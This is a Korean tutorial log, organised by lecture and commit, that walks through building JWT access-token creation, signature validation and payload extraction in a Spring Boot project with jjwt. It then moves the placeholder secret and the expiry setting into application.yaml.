 8  import java.security.Key;
 9  import java.util.Date;
10  import java.util.Map;
11
12  public class Ut {
13      public static class jwt {
14          public static String toString(String secret, int expireSeconds, Map<String, Object> body) {
15              ClaimsBuilder claimsBuilder = Jwts.claims();
16
17              for (Map.Entry<String, Object> entry : body.entrySet()) {
18                  claimsBuilder.add(entry.getKey(), entry.getValue());
19              }
20
21              Claims claims = claimsBuilder.build();
22
23              Date issuedAt = new Date();
24              Date expiration = new Date(issuedAt.getTime() + 1000L * expireSeconds);
25
26              Key secretKey = Keys.hmacShaKeyFor(secret.getBytes());
27
28              String jwt = Jwts.builder()
29                      .claims(claims)
30                      .issuedAt(issuedAt)
31                      .expiration(expiration)
32                      .signWith(secretKey)
33                      .compact();
34
35              return jwt;
36          }
37      }
38  }
```

- **[1]** 새 패키지 `com.back.standard.util`입니다. 위에서 말한 범용 도구 자리입니다.
- **[12]** `Ut`: 유틸 함수를 모아 두는 바깥 클래스입니다.
- **[13]** `public static class jwt`: JWT 관련 함수를 모으는 **정적 중첩 클래스**입니다. `static`이 붙은 중첩 클래스는 바깥 클래스 객체 없이 `Ut.jwt`로 바로 접근할 수 있습니다. 자바 관례상 클래스 이름은 대문자로 시작하지만, 여기서는 일부러 소문자 `jwt`로 지어 호출부가 `Ut.jwt.toString(...)`처럼 **"Ut의 jwt 기능"** 으로 읽히게 했습니다. 클래스라기보다 함수를 묶는 이름표로 쓰는 것입니다.
- **[14]** `toString(String secret, int expireSeconds, Map<String, Object> body)`: "내용을 JWT **문자열로** 바꾼다"는 뜻의 이름입니다.
  - `secret`: 서명에 쓸 시크릿 키 **문자열**. 키 객체 만들기는 함수 안에서 합니다.
  - `expireSeconds`: 만료까지의 시간을 **초** 단위로 받습니다. 밀리초보다 읽기 쉽습니다.
  - `body`: 토큰에 담을 내용. 값 타입이 `Object`라서 문자열, 숫자 등 무엇이든 담을 수 있습니다.
  - 모든 객체가 가진 `Object.toString()`(매개변수 없음)과는 매개변수가 달라서 **별개의 메서드**입니다. 이름만 같을 뿐 충돌하지 않습니다.
- **[15]** `Jwts.claims()`: 클레임을 하나씩 쌓아 가는 빌더(`ClaimsBuilder`)를 얻습니다.
- **[17~19]** `body`의 키·값 쌍을 하나씩 꺼내(`Map.Entry`) 클레임 빌더에 추가합니다.
- **[21]** `build()`로 완성된 클레임 객체(`Claims`)를 만듭니다.
- **[23~24]** 생성 시간과 만료 시간입니다. 초를 밀리초로 바꾸려고 `1000L`을 곱합니다. `L`의 이유는 C059 **[36]** 과 같습니다(`int` 곱셈 넘침 방지).
- **[26]** 시크릿 문자열을 바이트로 바꿔 서명 키를 만듭니다. C059의 `t2`와 달리 `getBytes()`에 문자셋을 지정하지 않았는데, 이 경우 JVM 기본 문자셋을 쓰며 Java 18부터 기본값이 UTF-8이므로(이 프로젝트는 Java 25) `t2`와 같은 바이트가 나옵니다. 변수 타입은 `SecretKey`의 상위 타입인 `java.security.Key`로 받았습니다.
- **[28~33]** C059 `t2`의 빌더 호출과 같습니다. 차이는 `.claims(...)`에 Map 대신 **[21]** 에서 만든 `Claims` 객체를 넘긴다는 점뿐입니다.
- **[35]** 완성된 JWT 문자열을 돌려줍니다.

**② `AuthTokenServiceTest.java`**

```java
 3  import com.back.standard.util.Ut;
...
24      @Autowired
25      private AuthTokenService authTokenService;
26      private final int expireSeconds = 60 * 60 * 24 * 365;
27      private final String secret = "abcdefghijklmnopqrstuvwxyz1234567890abcdefghijklmnopqrstuvwxyz1234567890";
...
37      void t2() {
38          // 토큰 만료기간: 1년
39          long expireMillis = 1000L * expireSeconds;
40
41          byte[] keyBytes = secret.getBytes(StandardCharsets.UTF_8);
...
60      @Test
61      @DisplayName("Ut.jwt.toString 를 통해서 JWT 생성, {name=\"Paul\", age=23}")
62      void t3() {
63          String jwt = Ut.jwt.toString(
64                  secret,
65                  expireSeconds,
66                  Map.of("name", "Paul", "age", 23)
67          );
68
69          assertThat(jwt).isNotBlank();
70
71          System.out.println("jwt = " + jwt);
72      }
```

- **[26~27]** `t2`와 `t3`가 같은 값을 쓰도록 만료 시간(초, 1년)과 시크릿 키를 필드로 뺐습니다. 초 단위라 60 × 60 × 24 × 365 = 31,536,000으로 `int`에 충분히 들어갑니다.
- **[39], [41]** `t2`도 이 필드를 쓰도록 바꿨습니다. 동작은 059와 같습니다.
- **[63~67]** `t2`의 열 줄 남짓한 생성 과정이 `Ut.jwt.toString` 호출 하나로 줄었습니다. 같은 시크릿, 같은 만료 기간, 같은 내용이므로 `t2`와 같은 형태의 JWT가 만들어집니다(생성 시각이 다르면 `iat`·`exp`가 달라 문자열 자체는 다를 수 있습니다).
- **[69~71]** `t2`와 같이 비어 있지 않은지 확인하고 출력합니다.

**테스트 결과**: `./gradlew test` 전체 통과 (28개)

## 67강: 엑세스 토큰 안에는 회원 정보가 들어 있어야 한다 (커밋 없음)

68강에서 엑세스 토큰을 실제로 만들기 전에, 토큰에 **무엇을 담아야 하는지** 정리합니다. 로그인부터 글 작성까지의 흐름을 apiKey 방식과 엑세스 토큰 방식으로 나란히 놓고 보면, 실행되는 SQL 수가 다릅니다.

**apiKey 방식: SQL 2번 (SELECT, INSERT)**

1. 로그인: 클라이언트가 `username`, `password`를 보내면, 백엔드는 회원을 조회(`findByUsername`)해 비밀번호를 확인하고 apiKey를 돌려줍니다.
2. 클라이언트는 apiKey를 쿠키나 localStorage 등에 저장해 두고, 이후 요청마다 재사용합니다.
3. 글 작성: 클라이언트가 `Authorization` 헤더나 `Cookie`로 apiKey를 보냅니다.
4. 백엔드는 **apiKey로 회원을 조회(`findByApiKey`, SELECT)** 합니다.
5. apiKey가 유효하면 그 회원을 작성자로 글을 저장(INSERT)하고 200, 없거나 유효하지 않으면 401을 돌려줍니다.

**엑세스 토큰(JWT) 방식: SQL 1번 (INSERT)**

1. 로그인: 같은 방식으로 회원을 확인한 뒤, 이번에는 accessToken을 돌려줍니다.
2. 클라이언트는 accessToken을 저장해 두고 이후 요청마다 재사용합니다.
3. 글 작성: `Authorization` 헤더나 `Cookie`로 accessToken을 보냅니다.
4. 백엔드는 **DB에 묻지 않고 accessToken 자체에서** 요청자(회원)를 식별하고 정보를 얻습니다. 이때 얻을 수 있는 것은 토큰에 넣어 둔 정보(여기서는 `id`, `username`)뿐입니다.
5. 토큰이 유효하면 글을 저장(INSERT)하고 200, 없거나 유효하지 않으면 401을 돌려줍니다.

차이는 4번 단계입니다. apiKey는 의미 없는 문자열이라 회원을 알려면 SELECT가 필요하지만, 엑세스 토큰은 **회원 정보를 토큰 안에 직접 담고 있어서** SELECT 없이 "누가 요청했는지"를 압니다(63강 2~3단계). 그래서 **엑세스 토큰에는 회원 정보가 들어 있어야** 합니다. 다음 68강에서는 회원의 `id`와 `username`을 담은 엑세스 토큰을 만듭니다.

## 68강: `authTokenService.genAccessToken` 구현

엑세스 토큰은 보통 **사용자 인증 정보를 담은 토큰**을 말하고, 보통 JWT 방식으로 만듭니다. 67강에서 정리한 대로 토큰 안에는 회원 정보가 들어 있어야 하므로, 회원을 받아 그 회원의 `id`와 `username`을 담은 JWT를 돌려주는 `genAccessToken(Member)`를 `AuthTokenService`에 만듭니다. JWT 생성 자체는 66강의 `Ut.jwt.toString`에 맡깁니다.

### 커밋 061: `AuthTokenService.genAccessToken` 구현 (68강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/domain/member/member/service/AuthTokenService.java` | 회원을 받아 `id`, `username`을 담은 엑세스 토큰(JWT)을 만드는 `genAccessToken(Member)` 추가 |
| `src/test/java/com/back/domain/member/member/service/AuthTokenServiceTest.java` | `MemberService` 주입, `user1` 회원으로 엑세스 토큰을 만드는 테스트 `t4` 추가 |

비어 있던 `AuthTokenService`에 첫 기능이 들어갑니다. 67강에서 정리한 대로 엑세스 토큰에 회원 정보(`id`, `username`)를 담아 만듭니다. 아직 로그인 API 등에서 이 토큰을 발급하지는 않고, 테스트로 토큰이 만들어지는지만 확인합니다.

#### 코드 상세 설명

> 줄 번호는 061 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `AuthTokenService.java`**

```java
 3  import com.back.domain.member.member.entity.Member;
 4  import com.back.standard.util.Ut;
...
 9  @Service
10  public class AuthTokenService {
11      public String genAccessToken(Member member) {
12          long id = member.getId();
13          String username = member.getUsername();
14
15          return Ut.jwt.toString(
16                  "abcdefghijklmnopqrstuvwxyz1234567890abcdefghijklmnopqrstuvwxyz1234567890",
17                  60 * 60 * 24 * 365,
18                  Map.of("id", id, "username", username)
19          );
20      }
21  }
```

- **[4]** 65강 설계대로 `AuthTokenService`는 jjwt(`io.jsonwebtoken`)를 `import`하지 않고, `Ut`만 씁니다.
- **[11]** `genAccessToken(Member member)`: 회원 한 명을 받아 그 회원의 엑세스 토큰 문자열을 돌려줍니다. `gen`은 generate(생성)의 줄임입니다.
- **[12]** 회원 번호. `BaseEntity`의 `id`는 `int`인데, `long` 변수에 담았습니다. `int`에서 `long`으로는 자동으로 넓혀 변환됩니다.
- **[13]** 회원 아이디(`username`).
- **[15~19]** 66강의 `Ut.jwt.toString`으로 JWT를 만듭니다.
  - **[16]** 시크릿 키. 테스트와 같은 72자 문자열을 **코드에 그대로** 적었습니다. 63강에서 본 것처럼 시크릿 키는 유출되면 안 되는 값이므로, 코드에 박아 두는 것은 임시 방편입니다.
  - **[17]** 만료 시간 1년(초 단위). 60강 비교표의 "짧음(15분~1시간)"과는 거리가 있는, 연습용 값입니다.
  - **[18]** 토큰에 담는 내용은 **`id`와 `username` 두 가지**입니다. 67강에서 본 것처럼 엑세스 토큰을 받은 서버는 이 두 값만큼은 DB 조회 없이 알 수 있습니다. 비밀번호나 apiKey 같은 민감한 값은 넣지 않습니다(65강: JWT는 누구나 내용을 볼 수 있음).

**② `AuthTokenServiceTest.java`**

```java
 3  import com.back.domain.member.member.entity.Member;
...
25      @Autowired
26      private MemberService memberService;
...
79      @Test
80      @DisplayName("authTokenService.genAccessToken(member);")
81      void t4() {
82          Member memberUser1 = memberService.findByUsername("user1").get();
83
84          String accessToken = authTokenService.genAccessToken(memberUser1);
85
86          assertThat(accessToken).isNotBlank();
87
88          System.out.println("accessToken = " + accessToken);
89      }
```

- **[25~26]** 테스트에 쓸 회원을 꺼내려고 `MemberService`를 주입받습니다.
- **[82]** 샘플 회원 `user1`을 DB에서 꺼냅니다. `findByUsername`은 `Optional<Member>`를 돌려주므로 `.get()`으로 꺼냅니다. 샘플 데이터에 `user1`이 반드시 있으므로 바로 `get()`해도 됩니다.
- **[84]** 그 회원의 엑세스 토큰을 만듭니다.
- **[86]** 토큰 문자열이 비어 있지 않은지 확인합니다.
- **[88]** 콘솔에 토큰을 출력합니다. 출력된 토큰을 [jwt.is](https://jwt.is/)에 넣어 보면 내용에 `user1`의 `id`, `username`과 `iat`, `exp`가 들어 있는 것을 볼 수 있습니다.

**테스트 결과**: `./gradlew test` 전체 통과 (29개)

## 69강: JWT 유효성 체크와 payload 추출

68강까지는 JWT를 **만드는** 쪽만 다뤘습니다. 하지만 엑세스 토큰은 클라이언트가 다시 보내 왔을 때 서버가 **검증하고 내용을 꺼낼 수 있어야** 쓸모가 있습니다. 63강에서 본 것처럼, 서버는 토큰을 저장해 두지 않고 시크릿 키 하나만으로 "우리가 발급한 토큰인지"를 판단합니다. 이번 강에서는 그 과정을 jjwt로 직접 해 봅니다.

65강의 테스트 `t2`(jjwt로 JWT 직접 생성)에 "만든 JWT를 같은 시크릿 키로 파싱하면 서명 검증이 통과하고, 넣었던 내용(payload)이 그대로 나온다"는 검사를 덧붙입니다. 아직 운영 코드는 바뀌지 않으며, 이 강에서 확인한 jjwt 사용법을 70·71강에서 `Ut.jwt`의 함수로 옮깁니다.

### 커밋 062: 테스트에서 JWT 서명 검증 후 payload 추출 (69강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/test/java/com/back/domain/member/member/service/AuthTokenServiceTest.java` | `t2`에서 만든 JWT를 `Jwts.parser()`로 검증·파싱하고, 꺼낸 payload가 처음 넣은 `{name=Paul, age=23}`을 포함하는지 검사. 기존 `System.out.println` 제거 |

JWT를 "만들기만 하고 출력해 보던" 테스트를 "만들고, 검증하고, 내용을 되찾는" 테스트로 바꿉니다. 테스트 코드만 바뀌는 커밋입니다.

#### 코드 상세 설명

> 줄 번호는 062 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `AuthTokenServiceTest.java`**

```java
 5  import io.jsonwebtoken.Claims;
...
18  import java.util.LinkedHashMap;
...
42      @Test
43      @DisplayName("jjwt 최신 방식으로 JWT 생성, {name=\"Paul\", age=23}, 그리고 payload 추출")
44      void t2() {
...
48          byte[] keyBytes = secret.getBytes(StandardCharsets.UTF_8);
49          SecretKey secretKey = Keys.hmacShaKeyFor(keyBytes);
...
55          Map<String, Object> payload = Map.of(
56                  "name", "Paul",
57                  "age", 23
58          );
59
60          String jwt = Jwts.builder()
61                  .claims(payload) // 내용
62                  .issuedAt(issuedAt) // 생성날짜
63                  .expiration(expiration) // 만료날짜
64                  .signWith(secretKey) // 키 서명
65                  .compact();
66
67          assertThat(jwt).isNotBlank();
68
69          // 키가 유효한지 테스트
70          Claims claims = Jwts.parser()
71                  .verifyWith(secretKey)
72                  .build()
73                  .parseSignedClaims(jwt)
74                  .getPayload();
75
76          Map<String, Object> parsedPayload = new LinkedHashMap<>(claims);
77
78          assertThat(parsedPayload)
79                  .containsAllEntriesOf(payload);
80      }
```

- **[55~58]** 토큰에 넣을 내용을 `payload` 변수로 먼저 뽑아 둡니다. 예전에는 `.claims(Map.of(...))` 안에 바로 썼지만, 나중에 [78~79]에서 "넣은 것과 꺼낸 것이 같은지" 비교하려면 원본이 변수로 남아 있어야 합니다.
- **[61]** 그래서 `claims(...)`에는 이 변수를 넘깁니다. 만드는 방식 자체는 65강과 같습니다.
- **[70~74]** JWT를 **읽는** jjwt 코드입니다. 만들 때의 `Jwts.builder()`와 짝을 이룹니다.
  - **[70]** `Jwts.parser()`: 파서 설정을 시작합니다.
  - **[71]** `verifyWith(secretKey)`: 서명을 **같은 시크릿 키**로 검증하라고 지정합니다. 63강에서 본 것처럼, 시크릿 키를 모르는 사람이 내용을 고쳐 만든 토큰은 여기서 걸러집니다.
  - **[72]** `build()`: 설정을 마친 파서 객체를 만듭니다.
  - **[73]** `parseSignedClaims(jwt)`: 실제로 문자열을 해석합니다. 서명이 맞지 않거나, 형식이 깨졌거나, 만료 시간이 지났으면 예외가 발생하고, 통과하면 검증된 결과가 나옵니다.
  - **[74]** `getPayload()`: 결과에서 내용 부분(`Claims`)을 꺼냅니다.
- **[76]** `Claims`는 jjwt가 제공하는 타입이지만 `Map<String, Object>`처럼 쓸 수 있어서, `new LinkedHashMap<>(claims)`로 평범한 `Map`에 옮겨 담을 수 있습니다. `LinkedHashMap`은 넣은 순서를 유지하는 `Map`입니다.
- **[78~79]** `containsAllEntriesOf(payload)`: "꺼낸 Map에 `payload`의 항목(`name=Paul`, `age=23`)이 **모두 들어 있는가**"를 봅니다. `isEqualTo`로 완전히 같은지 보지 않는 이유는, 꺼낸 Map에는 [62~63]에서 넣은 생성 시각(`iat`)과 만료 시각(`exp`)도 함께 들어 있기 때문입니다.

**테스트 결과**: `./gradlew test` 전체 통과 (29개)

## 70강: `Ut.jwt.isValid(secret, jwtStr)` 구현

69강에서 테스트 안에 직접 쓴 검증 코드를 66강의 `Ut.jwt.toString`처럼 유틸리티 함수로 옮깁니다. 65강에서 정한 설계대로 jjwt 라이브러리는 `Ut.jwt`만 직접 쓰고, 다른 코드는 `Ut.jwt`를 거칩니다. 첫 번째로 "이 JWT가 이 시크릿 키로 만든 유효한 토큰인가?"를 `true`/`false`로 돌려주는 `isValid`를 만듭니다.

### 커밋 063: `Ut.jwt.isValid`로 JWT 유효성 검사 (70강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/standard/util/Ut.java` | `Ut.jwt.isValid(secret, jwtStr)` 추가. 파싱에 성공하면 `true`, 예외가 나면 `false` |
| `src/test/java/com/back/domain/member/member/service/AuthTokenServiceTest.java` | `t3`(`Ut.jwt.toString`으로 생성)에 `Ut.jwt.isValid` 검사 추가. 기존 `System.out.println` 제거 |

`Ut.jwt`로 JWT를 만들고(66강) 검증하는 것까지 한 쌍이 됩니다.

#### 코드 상세 설명

> 줄 번호는 063 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `Ut.java`**

```java
 8  import javax.crypto.SecretKey;
...
39          public static boolean isValid(String secret, String jwtStr) {
40              SecretKey secretKey = Keys.hmacShaKeyFor(secret.getBytes());
41
42              try {
43                  Jwts.parser()
44                          .verifyWith(secretKey)
45                          .build()
46                          .parseSignedClaims(jwtStr);
47              } catch (Exception e) {
48                  return false;
49              }
50
51              return true;
52          }
```

- **[39]** `toString`과 마찬가지로 `Ut.jwt` 안의 `static` 메서드라서 `Ut.jwt.isValid(...)`로 부릅니다. 시크릿 키는 문자열로 받습니다.
- **[40]** 문자열 시크릿을 jjwt가 쓰는 HMAC 키 객체로 바꿉니다. `toString`(66강)에서 서명할 때와 같은 방법이어야 같은 키가 됩니다. `verifyWith`가 `SecretKey` 타입을 받으므로 [8]에서 `javax.crypto.SecretKey`를 import합니다.
- **[43~46]** 69강 테스트에서 본 파싱 코드와 같습니다. 여기서는 내용은 필요 없고 **파싱이 성공하는지**만 봅니다.
- **[47~49]** 서명이 틀렸거나(위조), 만료됐거나, 아예 JWT 형식이 아니면 `parseSignedClaims`가 예외를 던집니다. 어떤 예외든 `catch (Exception e)`로 받아 `false`를 돌려줍니다. 호출하는 쪽은 예외 처리 없이 `if`로 쓰면 됩니다.
- **[51]** 예외 없이 끝났다면 유효한 토큰입니다.

**② `AuthTokenServiceTest.java`**

```java
82      @Test
83      @DisplayName("Ut.jwt.toString 를 통해서 JWT 생성, {name=\"Paul\", age=23}, 그리고 jwt 유효성 체크")
84      void t3() {
85          String jwt = Ut.jwt.toString(
86                  secret,
87                  expireSeconds,
88                  Map.of("name", "Paul", "age", 23)
89          );
90
91          assertThat(jwt).isNotBlank();
92
93          assertThat(
94                  Ut.jwt.isValid(secret, jwt)
95          )
96                  .isTrue();
97      }
```

- **[85~89]** 66강에서 만든 `Ut.jwt.toString`으로 JWT를 만듭니다.
- **[93~96]** 같은 `secret`으로 검증하면 `true`여야 합니다. 출력해서 눈으로 보던 것을 자동 검사로 바꾼 것입니다.

**테스트 결과**: `./gradlew test` 전체 통과 (29개)

## 71강: `Map<String, Object>`를 돌려주는 `Ut.jwt.payload` 구현

70강의 `isValid`는 "유효한가"만 알려 줍니다. 실제 인증에서는 유효한 토큰에서 **누구인지**(내용)를 꺼내야 합니다. 69강 테스트에서 직접 쓴 "파싱 → `getPayload()` → `LinkedHashMap`으로 옮기기"를 `Ut.jwt.payload(secret, jwtStr)`로 옮깁니다. 유효하면 내용을 담은 `Map`, 유효하지 않으면 `null`을 돌려줍니다.

### 커밋 064: `Ut.jwt.payload`로 JWT payload를 `Map`으로 추출 (71강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/standard/util/Ut.java` | `Ut.jwt.payload(secret, jwtStr)` 추가. 검증에 성공하면 내용을 `LinkedHashMap`으로, 실패하면 `null` 반환 |
| `src/test/java/com/back/domain/member/member/service/AuthTokenServiceTest.java` | `t3`에 `Ut.jwt.payload`로 꺼낸 내용이 처음 넣은 Map을 포함하는지 검사 추가 |

이제 `Ut.jwt`에 만들기(`toString`), 검사하기(`isValid`), 꺼내기(`payload`)가 모두 갖춰집니다.

#### 코드 상세 설명

> 줄 번호는 064 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `Ut.java`**

```java
11  import java.util.LinkedHashMap;
...
55          public static Map<String, Object> payload(String secret, String jwtStr) {
56              SecretKey secretKey = Keys.hmacShaKeyFor(secret.getBytes());
57
58              try {
59                  return new LinkedHashMap<>(
60                          Jwts.parser()
61                                  .verifyWith(secretKey)
62                                  .build()
63                                  .parseSignedClaims(jwtStr)
64                                  .getPayload()
65                  );
66              } catch (Exception e) {
67                  return null;
68              }
69          }
```

- **[55]** 돌려주는 타입이 jjwt의 `Claims`가 아니라 자바 기본 `Map<String, Object>`입니다. 65강 설계처럼 jjwt는 `Ut.jwt` 안에서만 쓰기 때문에, 이 함수를 부르는 쪽(다음 강의 `AuthTokenService`)은 jjwt 타입을 몰라도 됩니다.
- **[56]** `isValid`와 같은 방식으로 키를 만듭니다.
- **[59~65]** 69강 테스트의 코드를 한 덩어리로 합친 것입니다. 서명을 검증하며 파싱하고(`verifyWith` → `parseSignedClaims`), 내용(`getPayload()`)을 꺼내, 새 `LinkedHashMap`에 옮겨 담아 바로 돌려줍니다. 검증을 통과한 경우에만 이 `return`에 도달합니다.
- **[66~68]** 위조·만료·형식 오류로 예외가 나면 `null`을 돌려줍니다. 호출하는 쪽은 "`null`이면 유효하지 않은 토큰"으로 판단하면 되므로, `isValid`를 따로 먼저 부를 필요가 없습니다.

**② `AuthTokenServiceTest.java`**

```java
84      void t3() {
85          Map<String, Object> payload = Map.of("name", "Paul", "age", 23);
86
87          String jwt = Ut.jwt.toString(
88                  secret,
89                  expireSeconds,
90                  payload
91          );
...
95          assertThat(
96                  Ut.jwt.isValid(secret, jwt)
97          )
98                  .isTrue();
99
100         Map<String, Object> parsedPayload = Ut.jwt.payload(secret, jwt);
101
102         assertThat(parsedPayload).containsAllEntriesOf(payload);
103     }
```

- **[85]** 69강의 `t2`와 같은 이유로, 넣을 내용을 변수로 빼 둡니다.
- **[100]** 새 함수로 내용을 꺼냅니다.
- **[102]** 넣은 `name`, `age`가 모두 들어 있어야 합니다. 꺼낸 Map에는 `iat`, `exp`도 있으므로 `containsAllEntriesOf`로 비교합니다(69강과 같음).

**테스트 결과**: `./gradlew test` 전체 통과 (29개)

## 72강: `authTokenService.payload` 도입

68강의 `genAccessToken`이 회원 정보(`id`, `username`)를 엑세스 토큰으로 만드는 함수라면, 이번에는 그 반대로 **엑세스 토큰에서 회원 정보를 되찾는** `payload(accessToken)`을 `AuthTokenService`에 만듭니다. 내부에서는 71강의 `Ut.jwt.payload`를 쓰고, 꺼낸 내용 중 엑세스 토큰에 필요한 `id`와 `username`만 골라 돌려줍니다.

두 함수가 같은 시크릿 키와 만료 시간을 써야 하므로, `genAccessToken` 안에 직접 적혀 있던 값도 클래스 필드로 뺍니다.

### 커밋 065: `AuthTokenService.payload`로 엑세스 토큰의 `id`, `username` 추출 (72강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/domain/member/member/service/AuthTokenService.java` | 시크릿 키·만료 시간을 필드(`secret`, `expireSeconds`)로 분리, `payload(accessToken)` 추가 |
| `src/test/java/com/back/domain/member/member/service/AuthTokenServiceTest.java` | `t4`에서 `genAccessToken`으로 만든 토큰을 `payload`로 다시 읽어 `user1`의 `id`, `username`이 나오는지 검사 |

엑세스 토큰을 "만들고(68강) 다시 읽는" 왕복이 `AuthTokenService` 수준에서 완성됩니다.

#### 코드 상세 설명

> 줄 번호는 065 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `AuthTokenService.java`**

```java
11      private final int expireSeconds = 60 * 60 * 24 * 365;
12      private final String secret = "abcdefghijklmnopqrstuvwxyz1234567890abcdefghijklmnopqrstuvwxyz1234567890";
13
14      public String genAccessToken(Member member) {
15          long id = member.getId();
16          String username = member.getUsername();
17
18          return Ut.jwt.toString(
19                  secret,
20                  expireSeconds,
21                  Map.of("id", id, "username", username)
22          );
23      }
24
25      public Map<String, Object> payload(String accessToken) {
26          Map<String, Object> parsedPayload = Ut.jwt.payload(secret, accessToken);
27
28          if (parsedPayload == null) return null;
29
30          int id = (int) parsedPayload.get("id");
31          String username = (String) parsedPayload.get("username");
32
33          return Map.of("id", id, "username", username);
34      }
```

- **[11~12]** 68강에서 `genAccessToken`의 인자로 바로 적었던 만료 시간(1년)과 시크릿 키를 필드로 뺍니다. 토큰을 만들 때와 읽을 때 **반드시 같은 시크릿 키**를 써야 하므로 한곳에 두는 것입니다. 이 값들은 다음 강(73강)에서 설정 파일로 옮깁니다.
- **[19~20]** `genAccessToken`은 같은 값을 필드에서 가져다 쓸 뿐 동작은 그대로입니다.
- **[26]** 71강의 `Ut.jwt.payload`로 서명을 검증하며 내용을 꺼냅니다.
- **[28]** 위조됐거나 만료된 토큰이면 `Ut.jwt.payload`가 `null`을 돌려주므로, 여기서도 그대로 `null`을 돌려줍니다.
- **[30~31]** `Map<String, Object>`에서 꺼낸 값은 `Object` 타입이라 원래 타입으로 **형 변환(캐스팅)** 합니다. 토큰을 만들 때 [15]에서 `long`으로 넣었지만, JWT 안에서는 JSON 숫자로 저장되었다가 읽힐 때 `Integer`로 돌아오므로 `(int)`로 꺼냅니다. 회원 `id`가 원래 `int`이기도 합니다.
- **[33]** `iat`, `exp` 같은 JWT 자체 정보는 빼고, 엑세스 토큰의 내용인 `id`와 `username`만 담아 돌려줍니다. 호출하는 쪽은 "이 토큰이 누구의 것인가"만 알면 되기 때문입니다.

**② `AuthTokenServiceTest.java`**

```java
106     @DisplayName("authTokenService.genAccessToken(member); authTokenService.payload(accessToken);")
107     void t4() {
108         Member memberUser1 = memberService.findByUsername("user1").get();
109
110         String accessToken = authTokenService.genAccessToken(memberUser1);
...
116         Map<String, Object> parsedPayload = authTokenService.payload(accessToken);
117
118         assertThat(parsedPayload)
119                 .containsAllEntriesOf(
120                         Map.of(
121                                 "id", memberUser1.getId(),
122                                 "username", memberUser1.getUsername()
123                         )
124                 );
125     }
```

- **[110]** 68강에서처럼 `user1`의 엑세스 토큰을 만듭니다.
- **[116]** 그 토큰을 `payload`로 다시 읽습니다.
- **[118~124]** 꺼낸 내용에 `user1`의 `id`와 `username`이 있어야 합니다. 즉 "토큰만 보고 누구인지 알 수 있다"는 67강의 내용을 코드로 확인하는 테스트입니다.

**테스트 결과**: `./gradlew test` 전체 통과 (29개)

## 73강: JWT 시크릿 키와 엑세스 토큰 만료 기간을 설정 파일에서 관리

72강까지 시크릿 키와 만료 시간은 `AuthTokenService`와 테스트 클래스에 **같은 값이 각각 문자열로 적혀** 있었습니다. 둘 중 하나만 바꾸면 값이 어긋나고, 값을 바꾸려면 자바 코드를 고쳐야 합니다. 이번 강에서는 두 값을 `application.yaml`의 `custom` 항목으로 옮기고, 스프링의 `@Value`로 필드에 주입받습니다.

옮기면서 값도 바뀝니다. 엑세스 토큰 만료 시간은 1년에서 **20분**으로 줄어듭니다. 엑세스 토큰은 서버가 저장하지 않으니 한 번 발급되면 만료 전까지 되돌릴 수 없으므로, 짧게 두는 것입니다. 짧아진 수명은 74·75강에서 apiKey를 계속 쓰는 이유와도 이어집니다.

### 커밋 066: JWT 시크릿 키와 만료 시간을 `application.yaml`로 이동 (73강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/resources/application.yaml` | `custom.jwt.secretKey`, `custom.accessToken.expirationSeconds`(20분) 추가 |
| `src/main/java/com/back/domain/member/member/service/AuthTokenService.java` | 하드코딩한 `secret`, `expireSeconds` 대신 `@Value`로 설정값 주입 |
| `src/test/java/com/back/domain/member/member/service/AuthTokenServiceTest.java` | 테스트도 같은 설정값을 `@Value`로 주입받도록 변경 |

이제 시크릿 키와 만료 시간은 설정 파일 한곳에서만 정해지고, 운영 코드와 테스트가 같은 값을 씁니다.

#### 코드 상세 설명

> 줄 번호는 066 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `application.yaml`**

```yaml
27      org.springframework.transaction.interceptor: TRACE
28  custom:
29    jwt:
30      secretKey: abcdefghijklmnopqrstuvwxyz0123456789abcdefghijklmnopqrstuvwxyz0123456789abcdefghijklmnopqrstuvwxyz0123456789
31    accessToken:
32      expirationSeconds: "#{60*20}"
```

- **[28]** `custom`은 스프링이 미리 정해 둔 항목이 아니라, 우리 앱만의 설정을 모아 두려고 새로 만든 이름입니다. `spring`, `logging` 같은 스프링 설정과 섞이지 않게 따로 묶습니다.
- **[29~30]** YAML은 들여쓰기로 계층을 표현하므로, 이 값의 전체 이름은 `custom.jwt.secretKey`입니다. 72강까지 쓰던 키보다 깁니다.
- **[31~32]** 전체 이름은 `custom.accessToken.expirationSeconds`입니다. 값 `#{60*20}`은 스프링의 **SpEL(Spring Expression Language) 식**으로, `@Value`로 주입될 때 계산되어 `1200`(초), 즉 **20분**이 됩니다. 계산식으로 적으면 "몇 분인지"가 한눈에 보입니다. YAML에서 `#`은 주석 기호이므로 값 전체를 따옴표로 감쌉니다.
- 이 파일은 `dev`, `test` 프로필 어디서나 공통으로 읽히는 기본 설정 파일이므로, 테스트(`@ActiveProfiles("test")`)에서도 같은 값이 쓰입니다.

**② `AuthTokenService.java`**

```java
 5  import org.springframework.beans.factory.annotation.Value;
...
12      @Value("${custom.accessToken.expirationSeconds}")
13      private int expireSeconds;
14
15      @Value("${custom.jwt.secretKey}")
16      private String secret;
```

- **[5]** `@Value`는 `org.springframework.beans.factory.annotation` 패키지의 어노테이션입니다. (Lombok에도 같은 이름의 `@Value`가 있으니 import를 헷갈리지 않아야 합니다.)
